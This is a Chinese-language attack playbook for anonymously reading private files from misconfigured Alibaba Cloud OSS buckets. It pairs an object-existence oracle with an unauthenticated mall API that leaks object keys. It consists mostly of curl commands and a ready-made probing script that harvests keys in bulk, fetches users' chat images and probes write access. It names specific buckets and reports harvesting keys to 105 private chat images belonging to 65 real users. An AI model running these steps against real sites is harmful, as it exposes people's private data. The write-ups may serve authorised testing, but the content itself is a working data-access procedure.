# 阿里云 OSS oss-cn-hongkong「禁列不禁读」+ 零鉴权接口泄 key —— 匿名批量读取用户聊天/商品图片

## 0. 适用面与前置
- 目标站点前端/接口里出现 `<bucket>.oss-cn-hongkong.aliyuncs.com`（或其它 `<region>` 原生端点、`oss-accelerate`）。
- 桶级 ACL 私有，但对象级被单独授权 public-read —— 云上极常见的一种错配：**禁列不禁读**。
- 零凭据：不需要 AK/SK、不签名、不带 Cookie。
- **致命前提**：执行机若开了 TUN / fake-IP / 全局代理，curl 必须 `--noproxy '*'`，python 必须 `trust_env=False`。否则拿到的是代理拦截页，会把「桶不存在/私有」判反。本类问题最大的假阳性来源。
- 只做只读 GET/HEAD；写探针用唯一随机 key，验完回读确认未落对象。

## 1. 桶级三态（先定性桶，不是结论）
```bash
B=https://<BUCKET>.oss-cn-hongkong.aliyuncs.com
curl -s --noproxy '*' "$B/?list-type=2&max-keys=1"
curl -s --noproxy '*' "$B/?acl"
curl -s --noproxy '*' "$B/?list-type=2&max-keys=1&prefix=chat/"
```
- 403 `<Code>AccessDenied</Code>` + `The bucket you access does not belong to you.`（EC 0003-00000905）⇒ 桶存在且**不是**你的，桶级私有。
- 404 `<Code>NoSuchBucket</Code>`（EC 0015-00000101）⇒ 桶名错/已删，别继续。
- 200 `<ListBucketResult>` ⇒ 匿名可列，直接全量拖，不用看后面。

注意：`?acl` 回 `You do not have read acl permission` **不代表**对象不可读——bucket policy 可以只授 `oss:GetObject` 给匿名。

## 2. 对象级存在性 oracle（决定性一发）
```bash
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "$B/zz-nonexist-<rand>/zz-<rand>.png"
# 对照：确认不是通配解析
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "https://zz<rand>.oss-cn-hongkong.aliyuncs.com/zz.png"
```
| 回显 | 结论 |
|---|---|
| `404` + `<Code>NoSuchKey</Code>`（EC 0026-00000001） | **匿名 GetObject 放行**，key 存在与否可被 oracle 区分 → 继续 |
| `403` + `AccessDenied` / `because of bucket acl` | 对象级也私有 → 收手 |
| `404` + `NoSuchBucket` 对真实桶 | 端点/桶名写错（优先排查代理） |

## 3. 真实对象读取（用服务端给的 key，不猜）
```bash
curl -s --noproxy '*' -r 0-15 -D- "$B/chat/10/1734719409599.png"
# 期望 HTTP/1.1 206 Partial Content
#      Content-Type: image/jpeg
#      Content-Range: bytes 0-15/107806
#      ffd8ffe0 00104a46   ← JPEG 魔数
curl -sI --noproxy '*' "$B/chat/10/1734719409599.png"   # 200 + Content-Length + ETag/Last-Modified
```
判据：`200/206` + 正确魔数（PNG `89504e47`、JPEG `ffd8ffe0`、PDF `25504446`）+ Content-Length 与 Range 总长一致。抽 20 个真实 key，若 20/20 均 200，则公读面确凿。

## 4. key 从哪来：零鉴权商城接口批量回吐
```bash
# 空 body + XHR 头即可，无需 token
curl -s --noproxy '*' -X POST -H 'X-Requested-With: XMLHttpRequest' \
  'https://<mall>/findGoodsList?goodsName=&goodsNo=&goodsType=&pageSize=3&pageNo=1'
# → 200 {"returnCode":"00","total":435,"mallGoodsXList":[{"mainImage":"https://<bucket>.oss-cn-hongkong.aliyuncs.com/chat/1984/1755017746786.png", ...}]}

# pageSize 拉到 1000 一次拿数百条；分页遍历取全
for p in $(seq 1 3); do
  curl -s --noproxy '*' -X POST -H 'X-Requested-With: XMLHttpRequest' \
    "https://<mall>/findGoodsList?goodsName=&goodsNo=&goodsType=&pageSize=1000&pageNo=$p"
done | grep -oE 'https://[a-z0-9-]+\.oss[-a-z0-9]*\.aliyuncs\.com/[^"\\ ]+' | sort -u > keys.txt

# 第二只桶常从配置/分类接口漏出（remark、typeIcon 等字段）
curl -s --noproxy '*' -X POST -H 'X-Requested-With: XMLHttpRequest' \
  'https://<mall>/findGoodsTypeList' | grep -oE 'https://[a-z0-9-]+\.oss[^"\\ ]+'
```
本批：两个桶（`gdwe243d`、`dfmall01`，均 oss-cn-hongkong）共汇总 450 条 key；其中 105 条形如 `/chat/<数字uid>/<13位毫秒>.png`，覆盖 65 个连续数字 uid —— 即真实用户间的聊天图片目录。

## 5. 写面必须单独证否（否则会误报"可篡改/可投毒"）
```bash
K="zz-artex-$(date +%s)-probe.txt"
curl -s --noproxy '*' -X PUT --data-binary 'ARTEX-PROBE' -D- "$B/$K"
# 期望 403 <Code>AccessDenied</Code> "You have no right to access this object because of bucket acl." (EC 0003-00000001)
curl -s --noproxy '*' -X POST -F "key=$K" -F "OSSAccessKeyId=AKIDFAKE" -F "policy=x" -F "signature=y" -F "file=@/etc/hostname" "$B/"
# 期望 403 <Code>InvalidAccessKeyId</Code>
curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' "$B/$K"   # 必须 404 NoSuchKey，证明未落对象
```
两项都阴性 → 只有读面，排除供应链投毒/页面劫持（若可写且可设 `Content-Type: text/html`，风险等级要重估）。

## 6. 可枚举性判定（直接决定严重度，别跳过）
```bash
# 相邻 uid / 同 uid 毫秒偏移 / 目录列举 各来几发
for u in 1411 1413 1414; do curl -s -o /dev/null -w "$u %{http_code}\n" --noproxy '*' "$B/chat/$u/1752307298360.png"; done
curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' "$B/?list-type=2&max-keys=1&prefix=chat/1412/"
curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' "$B/chat/318/1.png"
```
全部 `404 NoSuchKey` 且目录列举 `403` ⇒ **对象名不可预测、不可穷举**，可及范围严格等于「通过其它接口已泄露的 key 集合」。此情形不要写"全量用户聊天记录泄露"，按 medium 定级，并在报告里写清上限来源。

## 7. 判据汇总表
| 观测 | 含义 |
|---|---|
| ListBucket 403 + 随机 key 404 NoSuchKey | 桶私有 + 对象匿名公读 = **漏洞成立** |
| 随机桶 404 NoSuchBucket | 端点解析正常，排除代理/通配 |
| 真实 key 200/206 + 正确魔数 | 确认非错误页伪装 |
| PUT 403 bucket acl + 回读 404 | 写面阴性，仅"读" |
| 目录列举 403 + 相邻 key 全 404 | 不可枚举，定级收敛至接口已泄 key 数 |

## 8. 常见失败原因（排查顺序）
1. **挂了代理** → 一切 403/404 都不可信，先 `--noproxy '*'` 重打。
2. key 抄错（少一段 uid / 毫秒位数不对）→ 必然 404，别当成"不可读"。
3. 用 `oss-accelerate` 或 `oss-<region>-internal` 端点 → 公网不通，换原生 `<bucket>.oss-<region>.aliyuncs.com`。
4. 接口要 Referer/Origin 或 `X-Requested-With` → 补头；要登录态则说明 key 源不是匿名，漏报点在此。
5. 只打了 `?acl` 就下结论 → 会误判"不可读"，必须做对象级 oracle。

## 9. 一键盘点脚本（只读）
```bash
#!/usr/bin/env bash
# usage: ./oss_probe.sh <bucket> <region> <mall-host> [sample_key]
set -u
B="https://${1}.oss-${2}.aliyuncs.com"; M="$3"; K="${4:-}"
C="curl -sS --noproxy '*' -m 20 -A Mozilla/5.0"
echo "[1] ListBucket:"; $C -o /tmp/l.xml -w '%{http_code}\n' "$B/?list-type=2&max-keys=1"; head -c 300 /tmp/l.xml; echo
echo "[2] ?acl:";       $C -o /dev/null -w '%{http_code}\n' "$B/?acl"
echo "[3] oracle(random key):"; $C -o /tmp/o.xml -w '%{http_code}\n' "$B/zz-nonexist-$$/zz.png"; head -c 200 /tmp/o.xml; echo
echo "[4] oracle(random bucket):"; $C -o /dev/null -w '%{http_code}\n' "https://zz$$.oss-${2}.aliyuncs.com/zz.png"
echo "[5] key source:"; $C -X POST -H 'X-Requested-With: XMLHttpRequest' \
  "https://${M}/findGoodsList?goodsName=&goodsNo=&goodsType=&pageSize=1000&pageNo=1" \
  | grep -oE 'https://[a-z0-9-]+\.oss[-a-z0-9]*\.aliyuncs\.com/[^"\\ ]+' | sort -u | tee keys.txt | wc -l
if [ -n "$K" ]; then
  echo "[6] real key:"; $C -r 0-15 -D- "$B/$K" | tail -6
fi
echo "[7] write probe:"; $C -X PUT --data-binary 'ARTEX-PROBE' -o /tmp/w.xml -w '%{http_code}\n' "$B/zz-probe-$$.txt"; head -c 200 /tmp/w.xml; echo
```